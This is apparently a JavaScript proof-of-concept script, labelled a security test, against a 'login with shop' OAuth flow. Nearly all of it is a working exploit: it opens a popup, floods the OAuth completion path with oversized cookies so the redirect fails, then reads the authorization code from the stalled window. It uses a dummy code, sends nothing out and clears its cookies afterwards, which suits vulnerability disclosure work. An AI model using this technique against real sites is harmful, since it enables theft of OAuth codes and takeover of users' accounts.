// SECURITY TEST (mugalatoogin). Uses a dummy code only. Sends nothing anywhere; removes its own cookies.
(async function(){
  var out={origin:location.origin},el=document.getElementById('zqout'),P='/services/login_with_shop/buyer';
  var S=function(ms){return new Promise(function(r){setTimeout(r,ms)})};
  var W=async function(w,f){for(var i=0;i<60;i++){await S(250);try{if(w.document.readyState==='complete'&&f(w))return true}catch(e){}}return false};
  try{
    var n=new URLSearchParams(location.search).get('n')||'16',w=window.open('/pages/cart-handler','zqw','width=300,height=200');
    out.popup=await W(w,function(x){return x.location.pathname==='/pages/cart-handler'});
    for(var i=0;i<+n;i++)w.document.cookie='zqb'+i+'='+'a'.repeat(4000)+';path='+P+';Secure';
    w.location.href=P+'/complete?return_to='+encodeURIComponent('https://orders.mybillie.com/')+'&code=zqdummycode&state=zqdummystate';
    out.stayed=await W(w,function(x){return x.location.pathname===P+'/complete'});
    try{out.readUrl=w.location.href;out.title=w.document.title;out.code=new URLSearchParams(w.location.search).get('code')}catch(e){out.unreadable=e.name}
    w.location.href='/pages/cart-handler';await W(w,function(x){return x.location.pathname==='/pages/cart-handler'});
    for(i=0;i<+n;i++)w.document.cookie='zqb'+i+'=;path='+P+';Secure;max-age=0';
    w.close();
  }catch(e){out.err=String(e)}
  el.textContent=JSON.stringify(out);
})();
